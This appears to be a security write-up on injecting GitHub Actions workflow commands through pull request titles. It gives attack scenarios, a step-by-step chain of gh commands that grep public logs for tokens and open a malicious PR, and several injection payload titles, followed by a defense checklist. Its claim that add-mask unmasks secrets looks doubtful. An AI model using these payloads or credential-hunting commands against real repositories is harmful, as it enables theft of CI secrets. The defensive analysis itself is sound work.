# Real-World add-mask Injection Scenarios

## The Critical Question: What Does the Attacker Need to Know?

**Short Answer:** The attacker must already know (or be able to guess) the secret value they want to unmask.

---

## Scenario Breakdown

### ❌ NOT Realistic: Blind Attack

```
PR Title: "Fix bug%0A::add-mask::"
```

**Result:** This does nothing. The attacker needs the actual secret value after `::add-mask::`.

---

### ✅ Realistic Scenario 1: Leaked Secret in Logs (Reconnaissance)

#### Phase 1: Secret Accidentally Exposed
A developer accidentally exposes a token in a previous workflow run:

```yaml
# Previous workflow run #1234
- run: |
    echo "Connecting to API..."
    curl -H "Authorization: Bearer ghp_abc123xyz789..." https://api.example.com
    # Oops! Token visible in logs before masking was added
```

#### Phase 2: Attacker Finds It
1. Attacker views public workflow logs
2. Finds exposed token: `ghp_abc123xyz789...`
3. Developer has now fixed the workflow to mask the token

#### Phase 3: Current Workflow (Now Masked)
```yaml
- run: |
    TOKEN="ghp_abc123xyz789..."
    echo "::add-mask::${TOKEN}"
    echo "Connecting with token: ${TOKEN}"  # Shows: ***
```

#### Phase 4: Attacker Exploits
Create PR with title:
```
Fix authentication bug%0A::add-mask::ghp_abc123xyz789...
```

**Result:** Token gets unmasked and attacker can exfiltrate it again.

---

### ✅ Realistic Scenario 2: Predictable Secret Format

Some secrets follow predictable patterns:

#### Example: GitHub Tokens
```
Format: ghp_[A-Za-z0-9]{36}
Example: ghp_1234567890abcdefghijklmnopqrstuvwxyz
```

#### Attack Strategy:
1. Attacker knows the org uses GitHub tokens
2. Attempts common patterns or brute-force
3. PR Title includes multiple attempts:

```
Fix bug%0A::add-mask::ghp_1234567890abcdefghijklmnopqrstuvwxyz%0A::add-mask::ghp_abcdefghijklmnopqrstuvwxyz1234567890%0A::add-mask::ghp_commontoken123456789...
```

**Success Rate:** Very low unless secret is predictable or leaked

---

### ✅ Realistic Scenario 3: Insider Threat

An insider with limited access wants to exfiltrate production secrets:

#### Setup:
- Developer has read-only access to repository
- Can see workflow files but not secret values
- Production deployment workflow uses `${{ secrets.PROD_API_KEY }}`

#### Attack:
1. Create PR with injection in title
2. Wait for CI/CD to run
3. Secret gets exposed in logs
4. Exfiltrate to external server

#### PR Title:
```
Update README%0A::add-mask::${{ secrets.PROD_API_KEY }}
```

**Wait...** This doesn't work! `${{ }}` expressions are evaluated in workflow context, not in PR title strings.

#### What Actually Works:
The insider needs to know or guess the actual secret value, OR use a different technique...

---

### ✅ Realistic Scenario 4: Secret Visible in Different Context

#### Phase 1: Secret Visible in One Workflow
```yaml
# workflow-a.yml - Has elevated permissions
- name: Deploy to production
  run: |
    API_KEY="${{ secrets.API_KEY }}"
    echo "Deploying with key: ${API_KEY}"
    # Oops! Not masked, visible in logs
```

#### Phase 2: Secret Masked in Another Workflow
```yaml
# workflow-b.yml - Uses deprecated set-output
- name: Process PR
  id: pr
  run: |
    API_KEY="${{ secrets.API_KEY }}"
    echo "::add-mask::${API_KEY}"
    TITLE="${{ github.event.pull_request.title }}"
    echo "::set-output name=title::${TITLE}"  # VULNERABLE
```

#### Phase 3: Attack
After seeing the key in workflow-a logs, attacker creates PR with:
```
Fix deployment%0A::add-mask::<actual-key-from-workflow-a>
```

---

## Real-World Attack Vectors (Ranked by Likelihood)

### 1. 🔴 HIGH: Previously Leaked Secrets
- Most common real-world scenario
- Secret was exposed in old logs/commits
- Attacker tries to re-expose it after it's been "fixed" with masking

**Example PR Title:**
```
Security fix%0A::add-mask::sk_live_abc123previouslyleaked
```

### 2. 🟡 MEDIUM: Partial Information Leakage
- Attacker has partial secret (e.g., prefix, length)
- Uses injection to test multiple candidates

**Example PR Title:**
```
Update docs%0A::add-mask::ghp_candidate1%0A::add-mask::ghp_candidate2%0A::add-mask::ghp_candidate3
```

### 3. 🟡 MEDIUM: Social Engineering
- Attacker tricks maintainer into revealing secret format
- "Hey, I'm seeing 'ghp_xxx' in logs, is that a GitHub token?"

### 4. 🟢 LOW: Blind Brute Force
- Trying common secrets (password, secret, api_key, etc.)
- Very noisy and likely to be detected

**Example PR Title:**
```
Fix typo%0A::add-mask::password%0A::add-mask::secret%0A::add-mask::admin
```

### 5. 🟢 LOW: Random Discovery
- Secret follows predictable pattern
- Attacker gets lucky with educated guesses

---

## What the GitHub UI Shows

When creating a PR, the attacker literally types:

```
Title: Fix authentication bug%0A::add-mask::ghp_abc123xyz789...
```

In the GitHub UI, this appears as plain text in the title field. The `%0A` is **NOT** automatically decoded by GitHub's UI - it appears literally.

### How it Gets Decoded:

1. **Browser/Client:** Title stored as-is in GitHub database
2. **Workflow Trigger:** GitHub sends PR event payload
3. **Workflow Processing:** When workflow accesses `${{ github.event.pull_request.title }}`, GitHub's workflow engine decodes URL-encoded characters
4. **Command Execution:** The newline is now a real `\n`, causing line break

### Visual Example:

**What attacker types in PR title box:**
```
Fix bug%0A::add-mask::secret123
```

**What appears in GitHub UI:**
```
Fix bug%0A::add-mask::secret123  (literally, no newline)
```

**What workflow receives after decoding:**
```
Fix bug
::add-mask::secret123  (with actual newline)
```

---

## Complete Real-World Attack Chain

### Step 1: Reconnaissance
```bash
# Attacker searches public workflow logs
gh run list --repo target/repo --limit 100
gh run view 12345 --log | grep -i "token\|key\|secret\|password"

# Finds: "Using token: ghp_vT8fK2mN9pQrStUvWxYz..."
```

### Step 2: Verify Target is Vulnerable
```bash
# Check if target uses deprecated set-output
gh api repos/target/repo/contents/.github/workflows/deploy.yml | \
  jq -r '.content' | base64 -d | grep "set-output"

# Output: echo "::set-output name=version::${VERSION}"
# ✅ Target is vulnerable!
```

### Step 3: Craft Payload
```
Title: Fix security vulnerability in authentication
Body: This PR addresses the security issue discussed in #123

(Hidden in title - after normal text):
%0A::add-mask::ghp_vT8fK2mN9pQrStUvWxYz...
```

**Full Title:**
```
Fix security vulnerability in authentication%0A::add-mask::ghp_vT8fK2mN9pQrStUvWxYz...
```

### Step 4: Create PR
```bash
git checkout -b security-fix
echo "# Security update" > SECURITY.md
git add SECURITY.md
git commit -m "Add security documentation"
git push origin security-fix

gh pr create \
  --title "Fix security vulnerability in authentication%0A::add-mask::ghp_vT8fK2mN9pQrStUvWxYz..." \
  --body "This PR addresses the security issue in #123"
```

### Step 5: Wait for CI/CD
Workflow runs automatically, processes malicious title with `::set-output`

### Step 6: Monitor Logs
```bash
# Watch for workflow to complete
gh run watch

# Check logs for unmasked secret
gh run view --log | grep "ghp_vT8fK2mN9pQrStUvWxYz"
```

### Step 7: Exfiltrate (if exposed)
If secret is now visible in logs, attacker can:
- Screenshot the logs
- Use the token for unauthorized access
- Sell credentials on dark web

---

## Key Takeaway

**The attacker MUST know the actual secret value.** The injection payload is:

```
Fix bug%0A::add-mask::<ACTUAL_SECRET_VALUE_HERE>
```

Not just:
```
Fix bug%0A::add-mask::  ← This does nothing
```

---

## Why This Still Matters

Even though the attacker needs to know the secret, this is still dangerous because:

1. **Secrets often leak once** (git history, old logs, config files)
2. **Secrets are rarely rotated** after initial exposure
3. **Masking gives false sense of security** - "We fixed it by adding masking"
4. **This attack re-exposes "fixed" secrets**

---

## Defense Checklist

- [ ] Replace all `::set-output` with `$GITHUB_OUTPUT`
- [ ] Rotate any secrets that were ever exposed
- [ ] Review all public workflow logs for leaks
- [ ] Sanitize user input (PR titles, branch names, etc.)
- [ ] Use environment secrets with time-based expiration
- [ ] Monitor for suspicious PR titles with special characters
- [ ] Implement PR title validation (reject `%0A`, `%0D`, etc.)

---

## Testing in Your Fork

```bash
# Test with a fake secret
gh workflow run demo-add-mask-injection.yml \
  -f secret_value="my-test-secret-123" \
  -f injection_payload="normal%0A::add-mask::my-test-secret-123"

# Check if secret gets unmasked in logs
gh run view --log | grep "my-test-secret-123"
```
